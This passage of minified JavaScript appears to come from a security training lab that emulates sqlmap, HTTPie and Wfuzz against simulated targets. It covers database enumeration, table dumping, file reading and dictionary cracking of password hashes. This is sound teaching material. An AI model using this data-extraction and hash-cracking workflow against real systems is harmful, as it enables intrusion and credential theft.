`),e.sh.note("sqlmap.dbs",B.join())):m("unable to retrieve the database names")}let nt=t.T?.split(",").map(B=>B.trim()),xt=async B=>{if(t.D||pe==="sqlite")return Be(B);let se=await Ae()??[],oe=t["exclude-sysdbs"]?se.filter($e=>!M.system.includes($e)):se;return t["exclude-sysdbs"]&&p(`skipping system database${M.system.length>1?"s":""} '${M.system.join(", ")}'`),oe};if(t.tables||t.schema||t.all&&!t.dump){let B=await xt("table(s)");p(`fetching tables for database${B.length>1?"s":""}: '${B.map(Je).join(", ")}'`);let se=!1;for(let oe of B){let $e=await Xe(oe);$e?.length&&(se=!0,fe(`Database: ${Je(oe)}
[${$e.length} table${$e.length>1?"s":""}]
${me([""],$e.map(Te=>[Te]))}
`))}se||m("unable to retrieve the table names for any database"),e.sh.note("sqlmap.tables",B.join())}if(t.search){let B=t.C??t.T??t.D;if(!B)m("missing parameter, provide -D, -T or -C together with --search");else{let se=B.split(",").map(Te=>Te.trim().toLowerCase());p(`searching ${t.C?"columns":t.T?"tables":"databases"} LIKE '${B}'`);let oe=(await Ae()??[]).filter(Te=>!M.system.includes(Te)),$e=[];if(!t.C&&!t.T)fe(`found databases [${oe.filter(Te=>se.some(Re=>Te.toLowerCase().includes(Re))).length}]:
${oe.filter(Te=>se.some(Re=>Te.toLowerCase().includes(Re))).map(Te=>`[*] ${Te}
`).join("")}
`);else for(let Te of oe)for(let Re of await Xe(Te)??[])if(t.C){let _e=(await De(Te,Re)??[]).filter(et=>se.some(ae=>et[0].toLowerCase().includes(ae)));_e.length&&$e.push(`Database: ${Te}
Table: ${Re}
[${_e.length} column${_e.length>1?"s":""}]
${me(["Column","Type"],_e)}
`)}else se.some(_e=>Re.toLowerCase().includes(_e))&&$e.push(`Database: ${Te}
[1 table]
${me([""],[[Re]])}
`);(t.C||t.T)&&fe($e.length?`${t.C?"columns":"tables"} LIKE '${B}' were found in the following databases:
${$e.join("")}`:`no databases have ${t.C?"columns":"tables"} LIKE '${B}'
`)}}let Ge=async(B,se)=>{let oe=t["dump-all"]?(await xt(B)).filter($e=>t.D||!M.system.includes($e)):await Be(B);for(let $e of oe){let Te=nt;if(!Te&&(p(`fetching tables for database: '${Je($e)}'`),Te=await Xe($e),!Te)){m(`unable to retrieve the tables in database '${Je($e)}'`);continue}for(let Re of Te)await se($e,Re)}};if(((t.columns||t.schema)&&!t.search||t.count&&!t.dump)&&await Ge("table(s) columns",async(B,se)=>{if(t.count&&!t.columns&&!t.schema){let $e=await R.scalar(`(SELECT COUNT(*) FROM ${M.table(B,se)})`);if($e===null){S(`unable to retrieve the number of entries for table '${se}' in database '${Je(B)}'`);return}(t.counts??=[]).push([B,se,$e]);return}p(`fetching columns for table '${se}' in database '${Je(B)}'`);let oe=await De(B,se);if(!oe?.length){S(`unable to retrieve column names for table '${se}' in database '${Je(B)}'`);return}fe(`Database: ${Je(B)}
Table: ${se}
[${oe.length} column${oe.length>1?"s":""}]
${me(["Column","Type"],oe.sort(($e,Te)=>$e[0]<Te[0]?-1:1))}
`)}),t.counts){let B={};for(let[se,oe,$e]of t.counts)(B[se]??=[]).push([oe,$e]);for(let[se,oe]of Object.entries(B))fe(`Database: ${Je(se)}
${me(["Table","Entries"],oe.sort(($e,Te)=>Te[1]-$e[1]))}
`)}(t.dump||t["dump-all"])&&!t.search&&await Ge("table(s) entries",async(B,se)=>{let oe=t.C?.split(",").map(Ne=>Ne.trim());if(!oe&&(p(`fetching columns for table '${se}' in database '${Je(B)}'`),oe=(await De(B,se))?.map(Ne=>Ne[0]),!oe?.length)){S(`unable to enumerate the columns for table '${se}' in database '${Je(B)}'${nt?", skipping":""}`);return}oe=[...new Set(oe)].sort();let $e=M.table(B,se)+(t.where?` WHERE ${t.where}`:"");p(`fetching ${t.C?`entries of column(s) '${oe.join(",")}'`:"entries"} for table '${se}' in database '${Je(B)}'`),R.fast||p(`fetching number of ${t.C?`column(s) '${oe.join(",")}' `:""}entries for table '${se}' in database '${Je(B)}'`);let Te=oe.map(Ne=>M.id(Ne))[0],Re=await R.rows(oe.map(Ne=>M.id(Ne)),$e,Te,{start:t.start??1,stop:t.stop??1/0});if(Re===null){S(`unable to retrieve the entries ${t.C?`of columns '${oe.join(",")}' `:""}for table '${se}' in database '${Je(B)}'`);return}if(!Re.length){S(`table '${se}' in database '${Je(B)}' appears to be empty`);return}let _e=await Fi(oe,Re,se),et=Re.map(Ne=>oe.map((Fe,ft)=>{let ot=ge(Ne[ft]),rt=_e.get(ot.toLowerCase());return rt?`${ot} (${rt})`:ot}));fe(`Database: ${Je(B)}
Table: ${se}
[${et.length} entr${et.length>1?"ies":"y"}]
${me(oe,et)}
`);let ae=`${cs}/dump/${B.replace(/[<>]/g,"")}/${se}.csv`;It(e,ae.slice(0,ae.lastIndexOf("/")));let Ce=Ne=>/[",\n]/.test(Ne)?`"${Ne.replace(/"/g,'""')}"`:Ne,Me=t["csv-del"]??",";Ie(e,ae,[oe,...et].map(Ne=>Ne.map(Fe=>Ce(String(Fe))).join(Me)).join(`
`)+`
`),p(`table '${B==="<current>"?"SQLite_masterdb":B}.${se}' dumped to CSV file '${ae}'`),e.sh.note("sqlmap.dump",se)});let qe=async B=>{if(B=B.trim().replace(/;$/,""),!!B){if(/^select\b/i.test(B)){p(`fetching SQL SELECT statement query output: '${B}'`);let se=/^select\s+([\s\S]+?)\s+from\s+([\s\S]+)$/i.exec(B),oe=se&&/^([\s\S]*?)(?:\s+order\s+by\s+([\s\S]+?))?(?:\s+limit\s+(\d+))?$/i.exec(se[2]),$e=se?se[1].split(/,(?![^(]*\))/).map(Re=>Re.trim()):null;if(se&&$e.length&&!$e.includes("*")&&!($e.length===1&&/^\w+\(.*\)$/s.test($e[0])&&/count|max|min|sum|avg/i.test($e[0]))){let Re=await R.rows($e,oe[1],oe[2]??$e[0],{stop:oe[3]?+oe[3]:1e3,tell:!R.full});if(Re===null){S("the SQL query provided does not return any output"),fe(`${B}: None
`);return}fe(`${B} [${Re.length}]:
${Re.map(_e=>`[*] ${_e.map(ge).join(", ")}`).join(`
`)}

`);return}if($e?.includes("*")){S("'*' in a SELECT statement is not simulated here. Name the columns");return}let Te=await R.scalar(B);fe(`${B}: ${ms(Te)}
`);return}if(/^(insert|update|delete|drop|alter|create|truncate|grant)\b/i.test(B)){S("this statement would change the data of the client. sqlmap in this lab only reads");return}p(`fetching SQL query output: '${B}'`),fe(`${B}: ${ms(await R.scalar(B))}
`)}};if(t["sql-query"])for(let B of t["sql-query"].split(/;\s*(?=select)/i))await qe(B);if(t["sql-file"]){let B=xe(e,t["sql-file"]);if(B===null)m(`file '${t["sql-file"]}' does not exist`);else for(let se of B.split(";"))await qe(se)}if(t["sql-shell"])for(p(`calling ${M.name} shell. To quit type 'x' or 'q' and press ENTER`);;){let B=t.batch?"q":(await e.term.ask("sql-shell> ")).trim();if(/^(x|q|exit|quit)$/i.test(B))break;await qe(B)}if(t["file-read"])for(let B of t["file-read"].split(",")){if(p(`fetching file: '${B}'`),!M.file){we("reading files is not simulated here");continue}let se=await R.scalar(M.file(B));if(se===null||se===" "){q("ERROR",`the back-end DBMS did not return the file '${B}'. The user of the database may not read it, or it does not exist`);continue}let oe=`${cs}/files/${B.replace(/[^\w.-]/g,"_")}`;It(e,`${cs}/files`),Ie(e,oe,se),fe(`files saved to [1]:
[*] ${oe}

`)}t.fingerprint&&fe(`back-end DBMS: active fingerprint: ${M.name}
`)}async function Fi(R,M,pe){let fe=new Map,me={32:["0","md5_generic_passwd"],40:["100","sha1_generic_passwd"],64:["1400","sha256_generic_passwd"]},ge=new Map,we=[];if(R.forEach((De,Be)=>{let Je=M.map(nt=>nt[Be]).filter(nt=>/^(?:[0-9a-f]{32}|[0-9a-f]{40}|[0-9a-f]{64})$/i.test(nt??""));if(Je.length&&Je.length>=M.length/3){we.push(De);for(let nt of Je)ge.set(nt.toLowerCase(),me[nt.length])}}),!ge.size)return fe;if(p(`recognized possible password hashes in column${we.length>1?"s":""} '${we.join(", ")}'`),await N("do you want to store hashes to a temporary file for eventual further processing with other tools","N")){let De=`/tmp/sqlmaphashes-${Q(8)}.txt`;Ie(e,De,[...ge.keys()].join(`
`)+`
`),p(`writing hashes to a temporary file '${De}'`)}let ke=await C("do you want to crack them via a dictionary-based attack?","Y/n/q","Y");if(ke[0]==="Q")throw new zt(0);if(ke[0]!=="Y")return fe;for(let De of new Set([...ge.values()].map(Be=>Be[1])))p(`using hash method '${De}'`);e.out(`what dictionary do you want to use?
[1] default dictionary file '/usr/share/wordlists/passwords.txt' (press Enter)
[2] custom dictionary file
`);let be=Fo;if(await C(">","","1",{free:!0})==="2"){let De=await C("what's the custom dictionary's location?","","",{free:!0}),Be=xe(e,De);Be===null?m(`file '${De}' does not exist`):(be=Pe(Be),p("using custom dictionary"))}else p("using default dictionary");let Ae=await N("do you want to use common password suffixes? (slow!)","N")?["","1","123","2","12","3","13","7","11","!",".","2025","2026"]:[""];for(let De of new Set([...ge.values()].map(Be=>Be[1])))p(`starting dictionary-based cracking (${De})`);p("starting 2 processes ");let Xe=0;for(let[De]of new Set([...ge.values()]))for(let Be of Ae)for(let Je of be.slice(0,2e4)){++Xe%2e3===0&&await e.wait(0);let nt=Qe[De][5].make($t(Je+Be));ge.has(nt)&&!fe.has(nt)&&(fe.set(nt,Je+Be),p(`cracked password '${Je+Be}' for hash '${nt}'`))}return fe.size||S("no clear password(s) found"),fe}}}var Aa={"j|json":"bool","f|form":"bool",multipart:"bool",boundary:"str",raw:"str",pretty:"str","s|style":"str",unsorted:"bool",sorted:"bool","p|print":"str","h|headers":"bool","m|meta":"bool","b|body":"bool","v|verbose":"count",all:"bool","S|stream":"bool","o|output":"str","d|download":"bool","q|quiet":"count",session:"str","session-read-only":"str","a|auth":"str","A|auth-type":"str",offline:"bool",proxy:"many","F|follow":"bool","max-redirects":"int",timeout:"float","check-status":"bool","path-as-is":"bool",chunked:"bool",verify:"str",ssl:"str","I|ignore-stdin":"bool",help:"bool",version:"bool","default-scheme":"str",traceback:"bool",debug:"bool","format-options":"str","x|compress":"count"},co=(e,t)=>`usage:
    ${e} [METHOD] URL [REQUEST_ITEM ...]

error:
    ${t}

for more information:
    run '${e} --help' or visit https://httpie.io/docs/cli
`,La=e=>`usage:
  ${e} [METHOD] URL [REQUEST_ITEM ...]

HTTPie: a command line client for the web and for APIs.

Positional arguments:
  METHOD        GET without data, POST with data. Any other method can be written
  URL           the address. The scheme is http:// for "http" and https:// for "https". :3000/x means localhost
  REQUEST_ITEM
      ':'   a header                    X-API-Token:123
      '=='  a parameter in the address  search==oak
      '='   a data field (text)         name=Mary
      ':='  a data field (JSON)         married:=false  tags:='["a","b"]'
      '@'   a file field, with --form   cv@~/cv.txt
      '=@'  a field with the text of a file
      ':=@' a field with the JSON of a file

Predefined content types:
  --json, -j         data as a JSON object (default)
  --form, -f         data as a form
  --multipart        like --form, always multipart
  --raw RAW          data as it is

Output:
  --pretty {all,colors,format,none}
  --print, -p WHAT   H request headers, B request body, h answer headers, b answer body, m time
  --headers, -h      only the headers of the answer
  --body, -b         only the body of the answer
  --verbose, -v      the request too
  --all              redirects too, with --follow
  --output, -o FILE  save into a file
  --download, -d     save the body under its own name
  --quiet, -q

Sessions:
  --session NAME            keep cookies, headers and sign-in between requests
  --session-read-only NAME  use a session, do not change it

Authentication:
  --auth, -a USER:PASS | TOKEN
  --auth-type, -A {basic,bearer}

Network:
  --offline          build the request, but do not send it
  --proxy PROTOCOL:PROXY_URL   for example http:http://127.0.0.1:8118
  --follow, -F       follow redirects
  --max-redirects N
  --timeout SECONDS
  --check-status     an exit code for errors: 3, 4 or 5
  --path-as-is       do not change /../ in the address
  --verify no        accept every certificate

`,si=/^((?:\\.|[^\\:=@;])*?)(:=@|=@|==|:=|:|=|@|;)([\s\S]*)$/,uo=(e,t,s,n)=>{let o="    ",u=i=>`${s.bblu}${JSON.stringify(i)}${s.r}`;if(Array.isArray(e))return e.length?`[
${e.map(i=>o.repeat(t+1)+uo(i,t+1,s,n)).join(`,
`)}
${o.repeat(t)}]`:"[]";if(e&&typeof e=="object"){let i=Object.keys(e);return n&&i.sort(),i.length?`{
${i.map(h=>`${o.repeat(t+1)}${u(h)}: ${uo(e[h],t+1,s,n)}`).join(`,
`)}
${o.repeat(t)}}`:"{}"}return typeof e=="string"?`${s.yel}${JSON.stringify(e)}${s.r}`:`${s.blu}${JSON.stringify(e)}${s.r}`},po=Object.fromEntries(Object.keys(He).map(e=>[e,""])),ho=e=>async t=>{let s=t.name,{o:n,rest:o}=lt(t.args,Aa,{on:(f,g,z)=>new ye(co(s,f==="value"?`argument ${g.length>1?"--":"-"}${g}: expected one argument`:f==="unknown"?`unrecognized arguments: ${g}`:`argument ${g}: invalid ${f} value: '${z}'`),2)});if(n.version)return t.out(`3.2.4
`),0;if(n.help)return t.out(La(s)),0;if(!o.length)throw new ye(co(s,"the following arguments are required: URL"),2);let u=(f,g=2)=>{throw new ye(co(s,f),g)},i=null,h,q;o.length>1&&/^[A-Za-z]+$/.test(o[0])&&!si.test(o[0])?(i=o[0].toUpperCase(),h=o[1],q=o.slice(2)):[h,...q]=o;let p=n["default-scheme"]??e;if(/^:(\/|\d|$)/.test(h)&&(h="localhost"+(/^:\//.test(h)||h===":"?h.slice(1):h)),/^[a-z][\w+.-]*:\/\//i.test(h)||(h=`${p}://${h}`),!Oe(h))return t.err(`
${s}: error: InvalidURL: Invalid URL '${h}': No host supplied

`),1;/^https?:\/\/[^/?]+$/.test(h)&&(h+="/");let S=new Fn,m=[],P=[],O={},y=[],C=!1,N=f=>f.replace(/\\([:=@;\\])/g,"$1"),Z=f=>{let g=xe(t,f);return g===null&&u(`"${f}": [Errno 2] No such file or directory: '${f}'`,1),g},_=[];for(let f of q){let g=si.exec(f);g||u(`argument REQUEST_ITEM: '${f}' is not a valid value`);let[,z,W,le]=g,ve=N(z);if(W===":")le===""?_.push(ve):S.add(ve,le.trim());else if(W===";")S.add(ve,"");else if(W==="==")m.push([ve,le]);else if(W==="@")y.push([ve,le.split(";type=")[0],le.split(";type=")[1]]),C=!0;else{C=!0;let k=W.endsWith("@")?Z(le):le;if(W.startsWith(":="))try{k=JSON.parse(k)}catch(he){u(`argument REQUEST_ITEM: "${f}": Expecting value: line 1 column 1 (char 0)`)}P.push([ve,k,W]);let ee=/^[^[\]]+(\[[^\]]*\])+$/.test(ve)?[ve.split("[")[0],...[...ve.matchAll(/\[([^\]]*)\]/g)].map(he=>he[1])]:[ve],ie=O;ee.forEach((he,de)=>{let Ue=de===ee.length-1,Ee=he===""?Array.isArray(ie)?ie.length:0:/^\d+$/.test(he)&&Array.isArray(ie)?+he:he;Ue?ie[Ee]=k:(ie[Ee]??=ee[de+1]===""||/^\d+$/.test(ee[de+1])?[]:{},ie=ie[Ee])})}}let x=n.form||n.multipart;y.length&&!x&&u(`Invalid file fields (perhaps you meant --form?): ${y.map(f=>f[0]).join(", ")}`);let U="",X=null,Y="*/*",H=!n["ignore-stdin"]&&t.stdin!=null&&t.stdin!=="";if(n.raw!==void 0)U=ze(n.raw),C=!0,Y="application/json, */*;q=0.5",X="application/json";else if(H&&!C)U=ze(t.stdin),C=!0,Y="application/json, */*;q=0.5",X="application/json";else{if(H&&C)return t.err(`
${s}: error: Request body (from stdin, --raw or a file) and request data (key=value) cannot be mixed. Pass --ignore-stdin to let key/value take priority. See https://httpie.io/docs#scripting for details.

`),1;if(C)if(y.length||n.multipart){let f=n.boundary??mt(h+q.join()),g=[...P.map(([z,W])=>({name:z,body:ze(String(W))})),...y.map(([z,W,le])=>{let ve;try{ve=Go(t,W)}catch{u(`argument REQUEST_ITEM: "${z}@${W}": [Errno 2] No such file or directory: '${W}'`)}return{name:z,body:ve,filename:W.split("/").pop(),type:le??Co(W).split(";")[0]}})];U=Oo(g,f),X=`multipart/form-data; boundary=${f}`}else x?(U=P.map(([f,g])=>`${Dt(f).replace(/%20/g,"+")}=${Dt(String(typeof g=="object"?JSON.stringify(g):g)).replace(/%20/g,"+")}`).join("&"),X="application/x-www-form-urlencoded; charset=utf-8"):(U=ze(fo(O)),X="application/json",Y="application/json, */*;q=0.5");else n.json&&(Y="application/json, */*;q=0.5",X="application/json")}if(m.length&&(h+=(h.includes("?")?"&":"?")+m.map(([f,g])=>`${Dt(f)}=${Dt(g)}`).join("&").replace(/%20/g,"+")),!n["path-as-is"]){let f=Oe(h),g=[];for(let z of f.path.split("/"))z===".."?g.length>1&&g.pop():z!=="."&&g.push(z);g.join("/")!==f.path&&(h=`${f.scheme}://${f.host}${g.join("/")||"/"}${f.query?"?"+f.query:""}`)}i??=C?"POST":"GET";let F=Oe(h),V=n.session??n["session-read-only"],ne=V?/\//.test(V)?t.abs(V):`${t.who.home}/.config/httpie/sessions/${F.host.replace(/:/g,"_")}/${V}.json`:null,J={headers:[],cookies:[],auth:null};if(ne)try{J={...J,...JSON.parse(xe(t,ne)??"{}")}}catch{}let ce=new Ht(t.sh.now);for(let f of J.cookies??[])ce.set(`${f.name}=${f.value}; Path=${f.path??"/"}${f.secure?"; Secure":""}`,`${F.scheme}://${F.host}/`);let Q=new Fn([["Accept-Encoding","gzip, deflate"],["Accept",Y],["Connection","keep-alive"]]);(U!==""||/^(POST|PUT|PATCH)$/.test(i))&&Q.add("Content-Length",U.length),Q.add("User-Agent","HTTPie/3.2.4"),X&&Q.add("Content-Type",X);for(let f of J.headers??[])Q.set(f.name,f.value);if(n.auth!==void 0){let f=n["auth-type"]??"basic",g=n.auth;if(f==="digest")return t.err(`${s}: error: --auth-type digest is not simulated here
`),1;f==="basic"&&!g.includes(":")&&(g+=":"+await t.term.ask(`${s}: password for ${g}@${F.host}: `,{secret:!0})),J.auth=f==="bearer"?`Bearer ${g}`:"Basic "+it(ze(g))}J.auth&&Q.set("Authorization",J.auth);let c=new Set;for(let[f,g]of S)c.has(f.toLowerCase())?Q.add(f,g):Q.set(f,g),c.add(f.toLowerCase());for(let f of _)Q.del(f);Q.has("host")||Q.add("Host",F.host);let v=t.tty&&!n.output,E=n.print??(n.verbose?n.verbose>1?"HBhbm":"HBhb":n.headers?"h":n.body?"b":n.meta?"m":n.offline?"HB":n.download?"h":v?"hb":"b");/[^HBhbm]/.test(E)&&u(`argument --print/-p: invalid output option '${E}'`);let I=n.pretty??(v?"all":"none"),b=I==="all"&&v||I==="colors"?He:po,$=I==="all"||I==="format",w=!n.unsorted,A="",j=f=>{n.quiet||((n.output||n.download)&&(A+=f),n.output||(n.download?t.err:t.out)(f))},D=(f,g,z,W,le,ve)=>{if(W){let k=[...g];$&&w&&(k=k.map((ee,ie)=>[ee,ie]).sort((ee,ie)=>ee[0][0].toLowerCase()<ie[0][0].toLowerCase()?-1:ee[0][0].toLowerCase()>ie[0][0].toLowerCase()?1:ee[1]-ie[1]).map(ee=>ee[0])),j(`${f}
${k.map(([ee,ie])=>`${b.cyn}${ee}${b.r}: ${ie}
`).join("")}
`)}if(le&&z){let k=Nt(z);if(v&&/[\x00-\x08]/.test(z))k=`
+-----------------------------------------+
| NOTE: binary data not shown in terminal |
+-----------------------------------------+`;else if(($||b!==po)&&(/json/.test(ve??"")||/^\s*[[{]/.test(k)))try{k=uo(JSON.parse(k),0,b,w&&$)}catch{}j(k+(v||W?`
`:"")+(v?`
`:""))}},ue=(f,g)=>`${b.grn}${f}${b.r} ${Oe(g).target} ${b.blu}HTTP${b.r}/${b.blu}1.1${b.r}`;if(n.offline)return D(ue(i,h),Q,U,E.includes("H"),E.includes("B"),X),n.output&&Ie(t,n.output,A),0;let G=(n.proxy??[]).map(f=>/^(https?):(.+)$/.exec(f)).filter(Boolean).find(f=>f[1]===F.scheme)?.[2];if(ne){let f=ce.header(h,{});f&&!Q.has("cookie")&&Q.add("Cookie",f)}let te=new Ye(t,{via:"http",ua:null,proxy:G,insecure:/^(no|false)$/i.test(n.verify??""),timeout:n.timeout||60,gzip:!1,jar:ce}),L=0,K=i,d=h,T=U,a=Q,r,l=0;for(;;){let f=()=>!(n.follow&&r.ok&&[301,302,303,307,308].includes(r.status)&&r.headers.get("location"));if(r=await te.send({method:K,url:d,body:T,headers:[...a].filter(([le])=>!/^content-length$/i.test(le)),rawPath:n["path-as-is"]}),!r.ok){let le=r.error,ve=Oe(d),k=`HTTP${ve.scheme==="https"?"S":""}ConnectionPool(host='${ve.hostname}', port=${ve.port})`,ee=` while doing a ${K} request to URL: ${d}`;return t.err(`
${s}: error: ${le.code==="dns"?`gaierror: [Errno -2] Name or service not known
Couldn’t resolve the given hostname. Please check the URL and try again.`:le.code==="timeout"?`Request timed out (${(n.timeout||60).toFixed(1)}s).`:le.code==="cert"?`SSLError: ${k}: Max retries exceeded with url: ${ve.target} (Caused by SSLError(SSLCertVerificationError(1, '[SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed: ${le.text} (_ssl.c:1000)')))${ee}`:`ConnectionError: ${k}: Max retries exceeded with url: ${ve.target} (Caused by NewConnectionError("HTTP${ve.scheme==="https"?"S":""}Connection(host='${ve.hostname}', port=${ve.port}): Failed to establish a new connection: [Errno 111] Connection refused"))${ee}`}

`),le.code==="timeout"?2:1}if(r.keep(),(f()||L>=(n["max-redirects"]??30)||n.all||n.verbose)&&(D(ue(K,d),a,T,E.includes("H"),E.includes("B"),a.get("content-type")),E.includes("B")&&T&&j(`
`),D(`${b.blu}HTTP${b.r}/${b.blu}${r.proto==="h2"?"2":"1.1"}${b.r} ${r.status<300?b.grn:r.status<400?b.yel:b.red}${r.status}${b.r} ${b.cyn}${r.reason}${b.r}`,r.headers,r.body,E.includes("h"),E.includes("b")&&!n.download,r.headers.get("content-type")),E.includes("m")&&j(`Elapsed time: ${(r.ms/1e3).toFixed(6)}s

`)),f())break;if(L++>=(n["max-redirects"]??30))return t.err(`
${s}: error: Too many redirects (--max-redirects=${n["max-redirects"]??30}).

`),6;let z=Ve(d,r.headers.get("location"));if(!/^https?:/.test(z??""))break;let W=r.status===307||r.status===308;if(!W&&K!=="HEAD"&&(K="GET",T=""),a=a.copy(),W||a.del("content-length").del("content-type"),Oe(z).host!==Oe(d).host&&a.del("authorization"),a.set("Host",Oe(z).host),ne){a.del("cookie");let le=ce.header(z,{});le&&a.add("Cookie",le)}d=z}if(r.status>=300&&(n["check-status"]||n.download)&&(l=Math.floor(r.status/100),r.status<400&&!n.follow&&(l=3),(!v||n.quiet)&&t.err(`
${s}: warning: HTTP ${r.status} ${r.reason}

`)),n.download){let f=n.output??/filename="?([^";]+)/.exec(r.headers.get("content-disposition")??"")?.[1]??(Oe(d).path.split("/").pop()||"index.html");Ie(t,f,Nt(r.body)),t.err(`Downloading to ${f}
Done. ${r.body.length} bytes in 00:00.1 (${r.body.length*10} bytes/s)
`)}else n.output&&Ie(t,n.output,A);if(ne&&!n["session-read-only"]){let f=[...S].filter(([g])=>!/^(content-|if-|cookie|host)/i.test(g));It(t,ne.slice(0,ne.lastIndexOf("/"))),Ie(t,ne,JSON.stringify({__meta__:{about:"HTTPie session file",httpie:"3.2.4"},auth:J.auth,cookies:ce.list.map(g=>({name:g.name,value:g.value,domain:g.domain,path:g.path,secure:g.secure})),headers:[...(J.headers??[]).filter(g=>!f.some(([z])=>z.toLowerCase()===g.name.toLowerCase())),...f.map(([g,z])=>({name:g,value:z}))]},null,4)+`
`)}return l},fo=e=>Array.isArray(e)?`[${e.map(fo).join(", ")}]`:e&&typeof e=="object"?`{${Object.entries(e).map(([t,s])=>`${JSON.stringify(t)}: ${fo(s)}`).join(", ")}}`:JSON.stringify(e),Na={w:"many",z:"many",m:"str",u:"str",H:"many",b:"many",d:"str",X:"str",t:"int",s:"float",p:"many",L:"bool",follow:"bool",c:"bool",v:"bool",o:"str",f:"str",hc:"str",hl:"str",hw:"str",hh:"str",hs:"str",sc:"str",sl:"str",sw:"str",sh:"str",ss:"str",filter:"str",basic:"str",R:"int",h:"bool",help:"bool",version:"bool","req-delay":"int","conn-delay":"int",Z:"bool"},ni=`********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Usage:	wfuzz [options] -z payload,params <url>

	FUZZ, ..., FUZnZ  wherever you put these keywords wfuzz will replace them with the values of the specified payload.
	FUZZ{baseline_value} FUZZ will be replaced by baseline_value. It will be the first request performed and could be used as a base for filtering.

Options:
	-h                        : This help
	-c                        : Output with colors
	-v                        : Verbose information
	-f filename,printer       : Store results in the output file using the specified printer (raw, csv, json)
	-p addr                   : Use Proxy in format ip:port:type, for example 127.0.0.1:8118:HTTP
	-t N                      : Specify the number of concurrent connections (10 default)
	-s N                      : Specify time delay between requests (0 default)
	-R depth                  : not simulated here
	-L, --follow              : Follow HTTP redirections
	-u url                    : Specify a URL for the request
	-z payload                : file,name  range,0-10  list,a-b-c. An encoder comes third: file,name,md5
	-w wordlist               : Specify a wordlist file (alias for -z file,wordlist)
	-m iterator               : product (default), zip, chain
	-X method                 : Specify an HTTP method for the request
	-b cookie                 : Specify a cookie for the requests
	-d postdata               : Use post data (ex: "id=FUZZ&catalogue=1")
	-H header                 : Use header (ex:"Cookie:id=1312321&user=FUZZ")
	--basic user:pass         : Basic sign-in
	--hc/hl/hw/hh N[,N]+      : Hide responses with the specified code/lines/words/chars (Use BBB for taking values from baseline)
	--sc/sl/sw/sh N[,N]+      : Show responses with the specified code/lines/words/chars
	--ss/hs regex             : Show/hide responses with the specified regex within the content
`,oi={none:e=>e,md5:mt,base64:e=>it(ze(e)),urlencode:Dt,double_urlencode:e=>Dt(Dt(e)),hexlify:e=>[...ze(e)].map(t=>t.charCodeAt(0).toString(16).padStart(2,"0")).join(""),html_escape:e=>e.replace(/[&<>"]/g,t=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"})[t]),uri_unicode:e=>[...e].map(t=>"%u"+t.charCodeAt(0).toString(16).padStart(4,"0")).join("")};async function ri(e){let t=$=>new ye(`Fatal exception: ${$}`,255),{o:s,rest:n}=lt(e.args,Na,{on:($,w)=>t($==="value"?`Bad options: option ${w.length>1?"--":"-"}${w} requires argument`:`Bad options: option ${w} not recognized`)});if(s.version)return e.out(`3.1.0
`),0;if(s.h||s.help)return e.out(ni),0;if(s.R||s.filter)throw t(`${s.R?"-R":"--filter"} is not simulated here`);let o=s.u??n[0];if(!o)throw e.out(ni),t("Bad usage: You must specify a payload and a URL");/^https?:\/\//.test(o)||(o="http://"+o);let u=[],i=e.args.flatMap(($,w)=>$==="-w"?[["w",e.args[w+1]]]:$==="-z"?[["z",e.args[w+1]]]:$.startsWith("-w")&&$.length>2?[["w",$.slice(2)]]:$.startsWith("-z")&&$.length>2?[["z",$.slice(2)]]:[]);for(let[$,w]of i){let[A,...j]=$==="w"?["file",w]:w.split(","),D,ue;if(A==="file"){let re=j[0]==="stdin"||j[0]==="-"?e.stdin??"":xe(e,j[0]);if(ue=j[1],re===null)throw t(`Error opening file. [Errno 2] No such file or directory: '${j[0]}'`);D=Pe(re)}else if(A==="range"){let re=/^(\d+)-(\d+)$/.exec(j[0]??"");if(ue=j[1],!re)throw t('Bad range format (eg. "0-ffa")');D=Array.from({length:Math.max(0,Math.min(1e5,re[2]-re[1]+1))},(G,te)=>String(+re[1]+te).padStart(/^0\d/.test(re[1])?re[1].length:1,"0"))}else if(A==="list")D=(j[0]??"").split("-"),ue=j[1];else if(A==="stdin")D=Pe(e.stdin??"");else throw t(`Requested plugin ${A}. Error: this payload is not simulated here (file, range, list, stdin)`);for(let re of(ue??"").split("@").filter(Boolean)){if(!oi[re])throw t(`${re} encoder does not exist (-e encodings for a list of available encoders)`);D=D.map(oi[re])}u.push(D)}if(!u.length)throw t("Bad usage: You must specify a payload.");let h=u.map(($,w)=>w?`FUZ${w+1}Z`:"FUZZ"),q=(s.H??[]).map($=>{let w=$.indexOf(":");return[$.slice(0,w<0?void 0:w).trim(),w<0?"":$.slice(w+1).trim()]});s.b&&q.push(["Cookie",s.b.join("; ")]),s.basic&&q.push(["Authorization","BASIC"+s.basic]),s.d!==void 0&&(q.some(([$])=>/^content-type$/i.test($))||q.push(["Content-Type","application/x-www-form-urlencoded"]));let p=[o,s.d??"",s.X??"",...q.flat()].join(`
`),S=[],m=/(FUZ(?:\d+)?Z)\{([^}]*)\}/g;for(let $ of p.matchAll(m))S[h.indexOf($[1])]=$[2];let P=$=>$.replace(m,"$1");if(!h.some($=>p.includes($)))throw t("You must specify a payload, FUZZ words and number of payloads do not match!");if(h.some($=>!p.includes($)))throw t("FUZZ words and number of payloads do not match!");let O=s.m??"product",y;if(O==="zip"?y=u[0].slice(0,Math.min(...u.map($=>$.length))).map(($,w)=>u.map(A=>A[w])):O==="chain"?y=u.flat().map($=>[$]):y=u.reduce(($,w)=>$.flatMap(A=>w.map(j=>[...A,j])),[[]]),y.length>2e5)throw t("Too many combinations for this lab");let C=$=>s[$]?.split(",").map(w=>w.trim()),N={};for(let $ of["hc","hl","hw","hh","sc","sl","sw","sh"])s[$]!==void 0&&(N[$]=C($));let Z=s.hs&&at(s.hs),_=s.ss&&at(s.ss);if(Z===null||_===null)throw t("Invalid regex expression used in options");let x=s.p?.[0]?.replace(/^https?:\/\//,"").split(":"),U=new Ye(e,{via:"wfuzz",ua:"Wfuzz/3.1.0",proxy:x?`http://${x[0]}:${x[1]}`:void 0,insecure:!0,timeout:s["req-delay"]??90,threads:s.t??10,delay:(s.s??0)*1e3}),X=s.c?He:po,Y=($,w)=>($=P($),h.forEach((A,j)=>{w[j]!==void 0&&($=$.split(A).join(w[j]))}),$);e.out(`********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: ${P(o)}
Total requests: ${y.length}

=====================================================================
ID           Response   Lines    Word       Chars       Payload${" ".repeat(37)}
=====================================================================

